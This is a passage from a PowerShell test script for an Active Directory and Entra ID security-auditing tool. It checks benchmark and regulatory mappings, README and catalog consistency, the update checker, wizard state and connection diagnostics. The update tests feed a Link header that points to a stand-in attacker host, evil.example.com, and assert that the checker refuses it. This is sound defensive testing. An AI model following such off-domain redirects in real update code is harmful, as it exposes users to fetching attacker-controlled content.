Assert-True ((Get-CheckBenchmarks 'entra_global_admins_excessive') -contains 'CIS M365 1.1.3') 'benchmark: too many Global Admins maps to CIS M365 1.1.3'
Assert-True ((Format-CheckBenchmarks 'entra_weak_auth_methods') -eq 'CIS M365 5.2.3.5, 5.2.3.7') 'benchmark: the ids of one benchmark are grouped'
Assert-True ((Get-CheckBenchmarks 'krbtgt_password_old').Count -eq 0) 'benchmark: a check no benchmark names has no id'
# The COVERAGE.md tables and the data must not drift apart.
$covText = [System.IO.File]::ReadAllText((Join-Path $root 'COVERAGE.md'))
$covCis = @([regex]::Matches($covText, '(?m)^\| (\d[\d\.]*(?:-\d)?) \| (?:E5 )?L\d') | ForEach-Object { $_.Groups[1].Value } | Select-Object -Unique)
$dataCis = @($script:Benchmarks['CIS M365'].Items.Keys)
$covOnly = @($covCis | Where-Object { $dataCis -notcontains $_ })
$dataOnly = @($dataCis | Where-Object { $covCis -notcontains $_ })
Assert-True ($covOnly.Count -eq 0 -and $dataOnly.Count -eq 0) "CIS M365 items match COVERAGE.md (only in the doc: $($covOnly -join ', '); only in the code: $($dataOnly -join ', '))"
# Coverage rows: AD gets the STIG, Entra gets CIS M365, and an item with no check says so.
$bmAd = @(Get-BenchmarkCoverage -Catalog $script:CheckCatalog -Findings $r.Findings -NotEvaluated $r.NotEvaluated -Kind 'ad')
Assert-True (@($bmAd | Where-Object { $_.Benchmark -eq 'CIS M365' }).Count -eq 0 -and @($bmAd).Count -eq 36) "AD report shows the 36 STIG items only (got $(@($bmAd).Count))"
Assert-True ((@($bmAd | Where-Object { $_.Item -eq 'V-243478' })[0]).Status -eq 'Gaps found') 'benchmark: unconstrained delegation found in the demo'
Assert-True ((@($bmAd | Where-Object { $_.Item -eq 'V-243475' })[0]).Status -eq 'No check' -and (@($bmAd | Where-Object { $_.Item -eq 'V-243475' })[0]).Note -match 'network state') 'benchmark: an item IDWolf cannot see says why'
$bmHtml = ConvertTo-BenchmarkHtml -Catalog $script:CheckCatalog -Findings $r.Findings -NotEvaluated $r.NotEvaluated -Kind 'ad'
Assert-True ($bmHtml -match 'DISA Active Directory Domain STIG' -and $bmHtml -match 'Measured here: 18 of 36 items' -and $bmHtml -notmatch 'CIS Microsoft 365') 'benchmark HTML: the AD report carries the STIG table only'

# ------------------------------------------------------------------------ docs
# The README check tables are the catalog in another format. Hand-editing one and
# not the other advertises a check that does not exist, or hides one that does.
Write-Host "[docs]"
$readmeText = [System.IO.File]::ReadAllText((Join-Path $root 'README.md'))
$docCatalog = @{}
foreach ($k in $script:CheckCatalog.Keys) { $docCatalog[$k] = $script:CheckCatalog[$k] }
foreach ($k in $script:EntraCheckCatalog.Keys) { $docCatalog[$k] = $script:EntraCheckCatalog[$k] }
# | `check_id` | Severity | MITRE | What it flags |   (MITRE is blank for a check with none)
$docRows = [regex]::Matches($readmeText, '(?m)^\| `([a-z0-9_]+)` \| (Critical|High|Medium|Low) \|([^|]*)\|([^|]*)\|\s*$')
$docSeen = @{}
$docDupes = @()
$docUnknown = @()
$docDrift = @()
foreach ($m in $docRows) {
    $id = $m.Groups[1].Value
    if ($docSeen.ContainsKey($id)) { $docDupes += $id; continue }
    $docSeen[$id] = $true
    if (-not $docCatalog.ContainsKey($id)) { $docUnknown += $id; continue }
    $e = $docCatalog[$id]
    $sev = $m.Groups[2].Value
    $mit = $m.Groups[3].Value.Trim()
    $ttl = $m.Groups[4].Value.Trim()
    if ($sev -ne "$($e.Severity)") { $docDrift += "$id severity '$sev' vs catalog '$($e.Severity)'" }
    if ($mit -ne "$($e.Mitre)".Trim()) { $docDrift += "$id MITRE '$mit' vs catalog '$($e.Mitre)'" }
    if ($ttl -ne "$($e.Title)".Trim()) { $docDrift += "$id title '$ttl' vs catalog '$($e.Title)'" }
}
$docMissing = @($docCatalog.Keys | Where-Object { -not $docSeen.ContainsKey($_) } | Sort-Object)
Assert-True ($docRows.Count -eq $docCatalog.Count) "README check tables have one row per catalog entry ($($docRows.Count) rows, $($docCatalog.Count) checks)"
Assert-True ($docDupes.Count -eq 0) "README lists no check twice (twice: $($docDupes -join ', '))"
Assert-True ($docUnknown.Count -eq 0) "README names no check that does not exist (unknown: $($docUnknown -join ', '))"
Assert-True ($docMissing.Count -eq 0) "README lists every check in the catalog (missing: $($docMissing -join ', '))"
Assert-True ($docDrift.Count -eq 0) "README rows match the catalog severity, MITRE id and title ($($docDrift -join '; '))"
# The totals the two documents advertise. Every number below is one IDWolf claims
# about itself; the comparison table also quotes other tools' counts, which are
# theirs to change and are deliberately not asserted here.
$adCount = $script:CheckCatalog.Count
$enCount = $script:EntraCheckCatalog.Count
$covTotals = [System.IO.File]::ReadAllText((Join-Path $root 'COVERAGE.md'))
Assert-True ($readmeText -match "\*\*$adCount checks\*\*") "README advertises the real AD check count ($adCount)"
Assert-True ($readmeText -match "\*\*$enCount checks\*\*") "README advertises the real Entra check count ($enCount)"
Assert-True ($readmeText -match "\| $adCount checks \|") "README feature table advertises $adCount checks"
Assert-True ($readmeText -match "$adCount AD \+ $enCount Entra") "README comparison table advertises $adCount AD + $enCount Entra"
Assert-True ($covTotals -match "\($adCount AD, $enCount Entra\)") "COVERAGE.md advertises $adCount AD and $enCount Entra checks"
# ------------------------------------------------------------ regulatory mapping
Write-Host "[compliance]"
$allTypes = @($script:CheckCatalog.Keys) + @($script:EntraCheckCatalog.Keys)
$unmapped = @($allTypes | Where-Object { $c = Get-CheckControls $_; foreach ($fw in 'NIS2', 'ISO27001', 'DORA', 'GDPR') { if (-not @($c | Where-Object { $_.StartsWith("$fw ") }).Count) { return $true } }; $false })
Assert-True ($unmapped.Count -eq 0) "every AD and Entra check maps to NIS2, ISO 27001, DORA and GDPR (unmapped: $($unmapped -join ', '))"
foreach ($pair in @(
        @('dcsync_rights', 'ISO27001 A.8.2'), @('dcsync_rights', 'NIS2 21(2)(i)'), @('kerberos_rc4_allowed', 'NIS2 21(2)(h)'), @('kerberos_rc4_allowed', 'ISO27001 A.8.24'),
        @('ad_backup_overdue', 'ISO27001 A.8.13'), @('ad_backup_overdue', 'DORA 12(1)'), @('ad_backup_overdue', 'GDPR 32(1)(c)'), @('audit_policy_insufficient', 'NIS2 21(2)(b)'),
        @('audit_policy_insufficient', 'DORA 10(1)'), @('point_and_print_unsafe', 'ISO27001 A.8.8'), @('entra_admins_without_mfa', 'NIS2 21(2)(j)'), @('entra_admins_without_mfa', 'ISO27001 A.8.5'))) {
    Assert-True ((Get-CheckControls $pair[0]) -contains $pair[1]) "$($pair[0]) maps to $($pair[1])"
}
Assert-True (-not ((Get-CheckControls 'password_in_description') -contains 'ISO27001 A.8.2') -and -not ((Get-CheckControls 'entra_risky_delegated_grant') -contains 'NIS2 21(2)(j)')) 'no accidental theme from a word inside another (description / risky)'
$cov = @(Get-ComplianceCoverage -Catalog $script:CheckCatalog -Findings $r.Findings -NotEvaluated $r.NotEvaluated)
Assert-True ($cov.Count -eq 31 -and @($cov | Where-Object { $_.Framework -eq 'ISO27001' -and $_.Control -eq 'A.8.2' })[0].Status -eq 'Gaps found') 'coverage: 31 controls, privileged access gaps on the demo'
$covNe = @(Get-ComplianceCoverage -Catalog $script:CheckCatalog -Findings @() -NotEvaluated @($script:CheckCatalog.Keys | ForEach-Object { [PSCustomObject]@{ Type = $_ } }))
Assert-True (@($covNe | Where-Object { $_.Status -notin 'Not evaluated', 'No check' }).Count -eq 0) 'coverage: nothing evaluated reads as Not evaluated, never as clean'
# No AD check is about MFA: the AD report must say so, not count NIS2 (j) as clean.
Assert-True (@($cov | Where-Object { $_.Control -eq '21(2)(j)' })[0].Status -eq 'No check') 'coverage: a control with no AD check says No check'
Assert-True ((Format-CheckControls 'dcsync_rights') -eq 'NIS2 21(2)(i); ISO27001 A.5.15, A.5.18, A.8.2; DORA 9(4)(c); GDPR 32(1)(b)') "per-check controls text (got $(Format-CheckControls 'dcsync_rights'))"
$jlHtml = [System.IO.File]::ReadAllText((Join-Path $tmp 'jl.html'))
Assert-True ($jlHtml -match 'Regulatory mapping' -and $jlHtml -match 'Regulatory controls\.' -and $jlHtml -match 'Legislative Decree 138/2024') 'AD report has the regulatory mapping and per-check controls'
Assert-True ([System.IO.File]::ReadAllText((Join-Path $tmp 'ejl.html')) -match 'Regulatory mapping') 'Entra report has the regulatory mapping'
Assert-True (@($jlFind | Where-Object { @($_.controls).Count -eq 0 }).Count -eq 0 -and @(@($jlFind | Where-Object { $_.check -eq 'dcsync_rights' })[0].controls) -contains 'ISO27001 A.8.2') 'jsonl: every finding carries its controls'
$jlCsv = @(Import-Csv (Join-Path $tmp 'jl.csv'))
Assert-True (@($jlCsv | Where-Object { -not $_.Controls }).Count -eq 0) 'csv: Controls column filled'

# ------------------------------------------------------------ launcher version check (no network here)
Write-Host "[update]"
. (Join-Path $root 'lib\Update.ps1')
$tagsJson = '[{"name":"v1.6"},{"name":"v1.10"},{"name":"v1.9"},{"name":"latest"},{"name":"v2.0-beta"}]'
Assert-True ((Get-IDWolfLatestTag -TagsJson $tagsJson) -eq [version]'1.10') 'update: highest vX.Y tag wins, compared as a version (1.10 > 1.9), other tags ignored'
Assert-True ((Get-IDWolfLatestTag -TagsJson '[{"name":"v1.7"}]') -eq [version]'1.7' -and $null -eq (Get-IDWolfLatestTag -TagsJson 'not json') -and $null -eq (Get-IDWolfLatestTag -TagsJson '[]')) 'update: one tag, no tag and an unreadable answer'
$linkNext = '<https://api.github.com/repositories/1/tags?per_page=100&page=2>; rel="next", <https://api.github.com/repositories/1/tags?per_page=100&page=3>; rel="last"'
Assert-True ((Get-IDWolfNextPageUri -LinkHeader $linkNext) -eq 'https://api.github.com/repositories/1/tags?per_page=100&page=2' -and $null -eq (Get-IDWolfNextPageUri -LinkHeader '<https://evil.example.com/x>; rel="next"') -and $null -eq (Get-IDWolfNextPageUri -LinkHeader '<https://api.github.com/x?page=1>; rel="prev"')) 'update: follows the next page of the tag list, only on api.github.com'
$nGit = @(Get-IDWolfUpdateNotice -Current '1.7' -Latest ([version]'1.8') -IsGitClone $true)
$nZip = @(Get-IDWolfUpdateNotice -Current '1.7' -Latest ([version]'1.8'))
Assert-True ($nGit.Count -eq 2 -and $nGit[0] -match 'v1\.8 \(this copy is v1\.7\)' -and $nGit[1] -match 'git pull' -and $nZip[1] -match 'releases/tag/v1\.8' -and $nZip[1] -notmatch 'git pull') 'update: a newer tag is announced, with git pull on a clone and the release page otherwise'
Assert-True (@(Get-IDWolfUpdateNotice -Current '1.7' -Latest ([version]'1.7')).Count -eq 0 -and @(Get-IDWolfUpdateNotice -Current '1.8' -Latest ([version]'1.7')).Count -eq 0 -and @(Get-IDWolfUpdateNotice -Current '1.7' -Latest $null).Count -eq 0) 'update: same, older or unknown latest version says nothing'
$swU = [System.Diagnostics.Stopwatch]::StartNew()
$deadU = Get-IDWolfLatestVersion -Uri 'http://127.0.0.1:9/' -TimeoutMs 1500
Assert-True ($null -eq $deadU -and $swU.ElapsedMilliseconds -lt 5000) "update: no answer is silent and bounded ($($swU.ElapsedMilliseconds) ms)"
$oldNoUpd = $env:IDWOLF_NO_UPDATE_CHECK; $env:IDWOLF_NO_UPDATE_CHECK = '1'
$updOut = Show-IDWolfUpdateNotice -Current '0.1' -Root $root 6>&1 | Out-String
Assert-True (-not $updOut.Trim()) 'update: IDWOLF_NO_UPDATE_CHECK=1 turns the check off'
# Left on for the launcher runs below: they must not depend on GitHub.

# ------------------------------------------------------------ wizard: remembered choices, open the report
Write-Host "[wizard]"
$oldStateDir = $env:IDWOLF_STATE_DIR
$oldGeminiKey = $env:GEMINI_API_KEY; $env:GEMINI_API_KEY = $null
$env:IDWOLF_STATE_DIR = Join-Path $tmp 'state'
try {
    $statePath = Get-IDWolfStatePath
    Assert-True ($statePath -like "$tmp*wizard.json") 'IDWOLF_STATE_DIR moves the remembered-choices file'
    Save-IDWolfState -Section analyzer -Values @{ Snapshot = 'a.json'; AiMode = 'send'; ApiKey = 'AIzaSECRET'; BundlePassword = 'pw' }
    $st = Read-IDWolfState
    Assert-True ($st.analyzer.Snapshot -eq 'a.json' -and $st.analyzer.AiMode -eq 'send' -and -not $st.analyzer.ContainsKey('ApiKey')) 'state keeps listed keys only'
    Assert-True ([System.IO.File]::ReadAllText($statePath) -notmatch 'AIzaSECRET|BundlePassword') 'an API key or a password never reaches the state file'
    Save-IDWolfState -Section analyzer -Values @{ AiMode = $null }
    Assert-True (-not (Read-IDWolfState).analyzer.ContainsKey('AiMode') -and (Read-IDWolfState).analyzer.Snapshot -eq 'a.json') 'a null value removes one key and keeps the others'
    [System.IO.File]::WriteAllText($statePath, '{ not json')
    $st = Read-IDWolfState 3>$null
    Assert-True ($st.analyzer.Count -eq 0 -and $st.launcher.Count -eq 0) 'a damaged state file reads as empty instead of stopping the run'
    Clear-IDWolfState
    Assert-True (-not (Test-Path -LiteralPath $statePath)) 'Clear-IDWolfState deletes the file'
    # Default settings: listed keys only; forgetting the remembered answers keeps them.
    Save-IDWolfState -Section defaults -Values ([ordered]@{ Deep = 'y'; Next = 'Z'; OutFile = 'x.json'; ApiKey = 'AIzaSECRET' })
    Save-IDWolfState -Section launcher -Values @{ Deep = 'n'; LastRun = '1' }
    $st = Read-IDWolfState
    Assert-True ($st.defaults.Deep -eq 'y' -and $st.defaults.Next -eq 'Z' -and -not $st.defaults.ContainsKey('OutFile') -and -not $st.defaults.ContainsKey('ApiKey') -and $st.launcher.Deep -eq 'n') 'default settings keep listed keys only, apart from the remembered answers'
    Clear-IDWolfState -KeepDefaults
    $st = Read-IDWolfState
    Assert-True ($st.defaults.Deep -eq 'y' -and $st.launcher.Count -eq 0) 'Clear-IDWolfState -KeepDefaults forgets the answers and keeps the default settings'
    Clear-IDWolfState
    Assert-True (-not (Test-Path -LiteralPath $statePath)) 'Clear-IDWolfState without -KeepDefaults deletes the default settings too'

    # Opening the report: asked only at a console, .html only, only a file written by this run.
    $opened = New-Object System.Collections.Generic.List[string]
    $openFake = { param($p) $opened.Add($p) }
    $rep = Join-Path $tmp 'open_me.html'; Set-Content -LiteralPath $rep -Value '<html></html>'
    $exe = Join-Path $tmp 'open_me.exe'; Set-Content -LiteralPath $exe -Value 'x'
    Assert-True ((Request-OpenReport -Path $rep -Interactive $true -Ask { '' } -Open $openFake) -and $opened.Count -eq 1) 'Enter opens the report (default yes)'
    Assert-True (-not (Request-OpenReport -Path $rep -Interactive $true -Ask { 'n' } -Open $openFake) -and $opened.Count -eq 1) '"n" does not open it'
    Assert-True (-not (Request-OpenReport -Path $exe -Interactive $true -Ask { 'y' } -Open $openFake) -and $opened.Count -eq 1) 'a file that is not .html is never opened'
    Assert-True (-not (Request-OpenReport -Path $rep -Interactive $false -Ask { throw 'asked' } -Open $openFake)) 'no console: not even asked'
    Assert-True (-not (Request-OpenReport -Path $rep -Since (Get-Date).AddMinutes(5) -Interactive $true -Ask { 'y' } -Open $openFake)) 'a report older than this run is not offered'

    # Settings screen of a full run: edit by number, y/n and A/Z/S normalized, hidden keys not
    # offered, "-" clears, a bad choice is refused, Enter starts.
    $answers = New-Object System.Collections.Queue
    foreach ($x in @('2', 'YES', '3', 'q', '3', 'z', '9', '1', '-', '')) { $answers.Enqueue($x) }
    $set = [ordered]@{ Tenant = 'contoso.onmicrosoft.com'; Deep = 'n'; Next = 'A'; OutHtml = 'r.html' }
    $changed = New-Object System.Collections.Generic.List[string]
    $go = Edit-RunSettings -Settings $set -YesNo @('Deep') -Choices @{ Next = @('A', 'Z', 'S') } `
        -Visible { param($Key, $S) -not ($Key -eq 'OutHtml' -and $S.Next -ne 'A') } `
        -OnChange { param($Key, $Value) $changed.Add("$Key=$Value") } -Ask { param($q) $answers.Dequeue() } 6>$null
    Assert-True ($go -eq $true -and (Edit-RunSettings -Settings ([ordered]@{ A = '1' }) -Ask { 'q' } 6>$null) -eq $false) 'settings screen: Enter starts, Q cancels'
    Assert-True ($set.Deep -eq 'y' -and $set.Next -eq 'Z' -and $set.Tenant -eq '' -and $set.OutHtml -eq 'r.html' -and $answers.Count -eq 0) "settings screen edits by number, normalizes y/n and A/Z/S, clears with '-', hides what doesn't apply (got $(($set.GetEnumerator() | ForEach-Object { "$($_.Key)=$($_.Value)" }) -join ', '))"
    Assert-True (($changed -join ';') -eq 'Deep=y;Next=Z;Tenant=') "settings screen reports each change once, a refused value not at all (got $($changed -join ';'))"

    # A picker (the DC list) replaces the typed answer and reports the change like one.
    $answers = New-Object System.Collections.Queue
    foreach ($x in @('1', '1', '')) { $answers.Enqueue($x) }
    $set = [ordered]@{ Server = '' }
    $changed = New-Object System.Collections.Generic.List[string]
    $picks = New-Object System.Collections.Queue; foreach ($x in @('dc07.corp.local', 'dc07.corp.local')) { $picks.Enqueue($x) }
    [void](Edit-RunSettings -Settings $set -Pickers @{ Server = { param($Cur) $picks.Dequeue() } } -OnChange { param($Key, $Value) $changed.Add("$Key=$Value") } -Ask { param($q) $answers.Dequeue() } 6>$null)
    Assert-True ($set.Server -eq 'dc07.corp.local' -and ($changed -join ';') -eq 'Server=dc07.corp.local') "settings screen: a picker sets the value, picking the same one again is no change (got $($changed -join ';'))"

    # Session log: a transcript in .\output, one per session (a nested start is a no-op).
    $savedLog = $env:IDWOLF_LOG; $env:IDWOLF_LOG = $null
    Push-Location $tmp
    try {
        $noConsole = Start-IDWolfLog 'piped' 6>$null
        $lp = Start-IDWolfLog 'logtest' -Force 6>$null
        $inner = Start-IDWolfLog 'nested' -Force 6>$null
        Write-Host 'idwolf-log-marker' 6>$null
        Stop-IDWolfLog $inner 6>$null
        Stop-IDWolfLog $lp 6>$null
        $logText = if ($lp -and (Test-Path -LiteralPath $lp)) { [System.IO.File]::ReadAllText($lp) } else { '' }
        Assert-True ($lp -like '*output*logtest_*.log' -and -not $inner -and -not $noConsole -and $logText -match 'idwolf-log-marker' -and -not $env:IDWOLF_LOG -and -not @(Get-ChildItem (Join-Path $tmp 'output') -Filter 'nested_*').Count) "session log: written to output, console text in it, a nested start and a run without a console write nothing (got '$lp')"
    }
    finally { Pop-Location; $env:IDWOLF_LOG = $savedLog }

    # Connection helpers: nothing throws, an unreachable target comes back with a reason.
    . (Join-Path $root 'lib\Connection.ps1')
    $tp = @(Test-TcpPorts -TimeoutMs 500 -Targets @([ordered]@{ host = '127.0.0.1'; port = 1; service = 'x' }))
    Assert-True ($tp.Count -eq 1 -and -not $tp[0].open -and $tp[0].error -and $tp[0].service -eq 'x') "TCP test: a closed port is reported closed with a reason, extra keys kept (got: $($tp[0].error))"
    $dl = Get-DomainControllerList -Server '127.0.0.1:1'
    Assert-True ($dl.Error -and @($dl.Dcs).Count -eq 0) "DC list: no DC answering is a reason, not an exception (got: $($dl.Error))"
    $picked = Select-DomainController -Current 'dc01.corp.local' -Server '127.0.0.1:1' -Ask { param($q) '' } 6>$null
    $picked2 = Select-DomainController -Current 'dc01.corp.local' -Server '127.0.0.1:1' -Ask { param($q) '-' } 6>$null
    Assert-True ($picked -eq 'dc01.corp.local' -and $picked2 -eq '') "DC choice without a list: Enter keeps the current DC, '-' goes back to automatic"
    $diag = Get-ConnectionDiagnostics -Server '127.0.0.1:1' -Domain 'idwolf-test.invalid' -TimeoutMs 500
    Assert-True ($diag.ldap.error -and $diag.domainDns.error -and ($diag | ConvertTo-Json -Depth 6 -Compress) -match '"domain":"idwolf-test.invalid"') "connection diagnostics: failures recorded with reasons, serializable (ldap: $($diag.ldap.error))"
    # LDAPS: a port of its own forces the protocol, and a failed TLS bind names the certificate.
    $lp1 = Open-LdapRootDse -Server '127.0.0.1:1'
    $lp636 = Open-LdapRootDse -Server '127.0.0.1:636'
    Assert-True ($lp1.Error -and -not $lp1.Ssl -and $lp1.Protocol -eq 'LDAP' -and $null -eq $lp1.Root -and $lp636.Ssl -and $lp636.Protocol -eq 'LDAPS' -and $lp636.Prefix -eq 'LDAP://127.0.0.1:636/' -and $lp636.Error -match 'certificate') "LDAP route: dc:636 binds over LDAPS, a failure is a reason naming the certificate (got: $($lp636.Error))"
    # Neither 389 nor 636 answering (any machine that is not a DC): no bind tried, no 20 s wait.
    $loc = @(Test-TcpPorts -TimeoutMs 500 -Targets @([ordered]@{ host = '127.0.0.1'; port = 389 }, [ordered]@{ host = '127.0.0.1'; port = 636 }))
    if (-not @($loc | Where-Object { $_.open }).Count) {
        $lpNone = Open-LdapRootDse -Server '127.0.0.1' -TimeoutMs 500
        $diagNone = Get-ConnectionDiagnostics -Server '127.0.0.1' -Domain 'idwolf-test.invalid' -TimeoutMs 500
        Assert-True ($lpNone.Error -match '389 \(LDAP\) and 636 \(LDAPS\)' -and $diagNone.ldap.error -match '^not tried: TCP 389 \(LDAP\) and 636 \(LDAPS\)' -and $diagNone.ldap.protocol -eq 'LDAP') "LDAP route: with 389 and 636 both closed nothing is tried (got: $($lpNone.Error) / $($diagNone.ldap.error))"
    }

    # Rights check before a collection: no domain controller answering is a reason, never an error.
    $rights = Get-CollectorRights -Server '127.0.0.1:1'
    Assert-True ($rights.Error -and $null -eq $rights.DomainAdmin -and $null -eq $rights.Replication) "rights check: an unreachable DC comes back as unknown with a reason, no exception (got: $($rights.Error))"

    $sess = Get-SessionStatus
    Assert-True ($null -ne $sess -and @($sess.PSObject.Properties.Name) -join ',' -eq 'Elevated,OnDc,Rsat') 'session status: elevated, on a DC, RSAT, without throwing'
    # What the rights leave out, named from the catalog's Needs.
    $uacDa = [PSCustomObject]@{ DomainAdmin = $false; EnterpriseAdmin = $false; Replication = $false; FilteredByUac = $true; Error = '' }
    $gapTypes = @(Get-RightsGaps -Rights $uacDa -Deep $true | ForEach-Object { Get-ChecksNeeding -Catalog $script:CheckCatalog -Sections $_.Sections })
    Assert-True ($gapTypes.Count -eq 23 -and $gapTypes -contains 'fgpp_weak' -and $gapTypes -contains 'adcs_esc7' -and $gapTypes -contains 'laps_readers' -and $gapTypes -contains 'pwq_empty_password' -and @(Get-RightsGaps -Rights $uacDa)[0].Reason -match 'filtered by UAC') "rights gaps: a UAC-filtered admin with -Deep misses 23 checks, named by reason (got $($gapTypes.Count))"
    $fullDa = [PSCustomObject]@{ DomainAdmin = $true; EnterpriseAdmin = $false; Replication = $true; FilteredByUac = $false; Error = '' }
    Assert-True (@(Get-RightsGaps -Rights $fullDa -Deep $true).Count -eq 0 -and @(Get-RightsGaps -Rights $rights).Count -eq 0) 'rights gaps: none for a Domain Admin with replication rights, none claimed when the rights could not be read'

    # Password-quality reports: only the snapshot's domain, newest first; the analyzer refuses
    # a report of another domain.
    $pqDir = Join-Path $tmp 'pqpick'; New-Item -ItemType Directory -Force $pqDir | Out-Null
    $pqEx = [System.IO.File]::ReadAllText((Join-Path $root 'examples\passwordquality.example.json'))
    [System.IO.File]::WriteAllText((Join-Path $pqDir 'pwq_a_old.json'), $pqEx)
    [System.IO.File]::WriteAllText((Join-Path $pqDir 'pwq_z_other.json'), $pqEx.Replace('"moosebank.local"', '"other.example"'))
    [System.IO.File]::WriteAllText((Join-Path $pqDir 'passwordquality_new.json'), $pqEx)
    (Get-Item (Join-Path $pqDir 'pwq_a_old.json')).LastWriteTime = (Get-Date).AddDays(-2)
    (Get-Item (Join-Path $pqDir 'pwq_z_other.json')).LastWriteTime = (Get-Date).AddDays(1)
    $pqPick = @(Get-PasswordQualityCandidates -Domain 'moosebank.local' -Dirs @($pqDir) | ForEach-Object { Split-Path -Leaf $_ })
    Assert-True (($pqPick -join ',') -eq 'passwordquality_new.json,pwq_a_old.json' -and @(Get-PasswordQualityCandidates -Domain '' -Dirs @($pqDir)).Count -eq 0) "password-quality reports offered: the snapshot's domain only, newest first (got $($pqPick -join ','))"
    Assert-True ((Get-SnapshotDomainName (Join-Path $tmp 'demo.json')) -eq 'moosebank.local' -and (Get-SnapshotDomainName (Join-Path $tmp 'entra.json')) -eq '') 'snapshot domain read from a plain AD snapshot, empty for Entra'
    $pqRefused = ''
    try { & (Join-Path $root 'IDWolf.ps1') -Snapshot (Join-Path $tmp 'demo.json') -PasswordQualityFile (Join-Path $pqDir 'pwq_z_other.json') -OutHtml (Join-Path $pqDir 'r.html') -SkipLLM *>$null }
    catch { $pqRefused = $_.Exception.Message }
    Assert-True ($pqRefused -match 'is for other\.example, the snapshot for moosebank\.local' -and -not (Test-Path -LiteralPath (Join-Path $pqDir 'r.html'))) "analyzer refuses a password-quality report of another domain (got: $pqRefused)"

    # The analyzer wizard end to end, answers piped in (Read-Host reads them; no browser is
    # offered because input is redirected). Run 1 answers everything, run 2 reuses it.
    $wizExe = (Get-Process -Id $PID).Path
    $wizDemo = Join-Path $tmp 'demo.json'
    $wizHtml = Join-Path $tmp 'wiz1.html'
    # A folder of its own: the wizard offers the snapshots and packages it finds in the current
    # folder, and the encrypted bundle written above would ask for its password.
    $wizDir = Join-Path $tmp 'wizcwd'; New-Item -ItemType Directory -Force $wizDir | Out-Null
    Push-Location $wizDir
    try {
        $in1 = @($wizDemo, $wizHtml, 'n', 'n', 'n', 'n', 'S', '') -join "`n"
        $o1 = $in1 | & $wizExe -NoProfile -ExecutionPolicy Bypass -File (Join-Path $root 'IDWolf.ps1') 2>&1 | Out-String
        $st = Read-IDWolfState
        Assert-True ((Test-Path -LiteralPath $wizHtml) -and $st.analyzer.Snapshot -eq $wizDemo -and $st.analyzer.AiMode -eq 'skip' -and $st.analyzer.LastReport -eq $wizHtml) "wizard run 1 writes the report and remembers snapshot, AI mode and report: $(if (-not (Test-Path -LiteralPath $wizHtml)) { $o1 })"
        $o2 = (@('', '') -join "`n") | & $wizExe -NoProfile -ExecutionPolicy Bypass -File (Join-Path $root 'IDWolf.ps1') 2>&1 | Out-String
        Assert-True ($o2 -match 'Last analysis: ' -and $o2 -match 'Report written to ' -and $o2 -notmatch 'Snapshot not found') 'wizard run 2 offers the same settings and runs on Enter, Enter'
        # A key pasted for the AI step is used for that run only.
        $in3 = @('n', '', '', 'n', 'n', 'n', 'n', 'G', '', 'AIzaFAKEKEY0123456789', '', '', 'n') -join "`n"
        $o3 = $in3 | & $wizExe -NoProfile -ExecutionPolicy Bypass -File (Join-Path $root 'IDWolf.ps1') 2>&1 | Out-String
        Assert-True ((Read-IDWolfState).analyzer.AiMode -eq 'send' -and [System.IO.File]::ReadAllText($statePath) -notmatch 'AIzaFAKEKEY') "wizard remembers AI mode 'send' but never the pasted key"

        # A newer snapshot than the last analyzed one is offered in its place, same settings.
        $wizNewer = Join-Path $wizDir 'adsnapshot_newer.json'
        Copy-Item -LiteralPath $wizDemo -Destination $wizNewer
        (Get-Item -LiteralPath $wizNewer).LastWriteTime = (Get-Date).AddMinutes(1)
        $o4 = (@('', '') -join "`n") | & $wizExe -NoProfile -ExecutionPolicy Bypass -File (Join-Path $root 'IDWolf.ps1') 2>&1 | Out-String
        Assert-True ($o4 -match 'A newer snapshot is here: .*adsnapshot_newer\.json' -and $o4 -match 'Report written to ' -and (Read-IDWolfState).analyzer.Snapshot -like '*adsnapshot_newer.json') "wizard offers a snapshot newer than the last analyzed one: $(if ($o4 -notmatch 'A newer snapshot') { $o4 })"
        Remove-Item -LiteralPath $wizNewer

        # Launcher: a snapshot collected but never analyzed is offered on the next start. The AI
        # step is asked too: skip runs the analyzer with -SkipLLM, so it never asks at the end.
        Save-IDWolfState -Section pending -Values @{ Kind = 'ad'; Snapshot = $wizDemo; CollectedAt = '2026-10-15 10:00' } -Replace
        $lHtml = Join-Path $tmp 'launch1.html'
        $inL = @('', 'A', $lHtml, 'S', 'Q') -join "`n"
        $oL = $inL | & $wizExe -NoProfile -ExecutionPolicy Bypass -File (Join-Path $root 'Start-IDWolf.ps1') 2>&1 | Out-String
        $st = Read-IDWolfState
        Assert-True ($oL -match 'was never analyzed or packaged' -and (Test-Path -LiteralPath $lHtml) -and -not $st.pending.Snapshot -and $st.launcher.Ai -eq 'S' -and $oL -notmatch 'send to Gemini') "launcher picks up a pending snapshot, analyzes it with the AI step skipped and clears it: $(if (-not (Test-Path -LiteralPath $lHtml) -or $oL -match 'send to Gemini') { $oL })"
        # Full Entra run: the questions, then the settings screen; a change there is remembered,
        # Q cancels before anything is collected. The next start offers the same run again and
        # shows the screen without asking the questions.
        $in8 = @('2', '', '', 'n', 'Z', '2', 'contoso.example', 'Q', 'Q') -join "`n"
        $o8 = $in8 | & $wizExe -NoProfile -ExecutionPolicy Bypass -File (Join-Path $root 'Start-IDWolf.ps1') 2>&1 | Out-String
        $st = Read-IDWolfState
        Assert-True ($o8 -match 'Settings:' -and $o8 -match 'Tenant \(empty = sign-in default\)\s+contoso\.example' -and $o8 -match 'Cancelled: nothing collected' -and $o8 -notmatch 'Running Collect-EntraSnapshot\.ps1' -and $st.launcher.Tenant -eq 'contoso.example' -and $st.launcher.LastRun -eq '2') "full run shows the settings screen, remembers an edit, Q collects nothing: $(if ($o8 -notmatch 'Cancelled: nothing collected') { $o8 })"
        $oR = (@('', 'Q', 'Q') -join "`n") | & $wizExe -NoProfile -ExecutionPolicy Bypass -File (Join-Path $root 'Start-IDWolf.ps1') 2>&1 | Out-String
        Assert-True ($oR -match 'Last time: full Entra run, tenant contoso\.example' -and $oR -match 'as last time' -and $oR -match 'Settings:' -and $oR -match 'Cancelled: nothing collected') "repeating the last run goes straight to the settings screen: $(if ($oR -notmatch 'Settings:') { $oR })"
        # Single Entra collection (5): same screen, "Then" starts at S whatever the full run
        # remembers, and is not saved; switching it to A shows the AI step.
        $in5 = @('n', '5', '', '', 'n', '4', 'A', 'Q', 'Q') -join "`n"
        $o5 = $in5 | & $wizExe -NoProfile -ExecutionPolicy Bypass -File (Join-Path $root 'Start-IDWolf.ps1') 2>&1 | Out-String
        $st = Read-IDWolfState
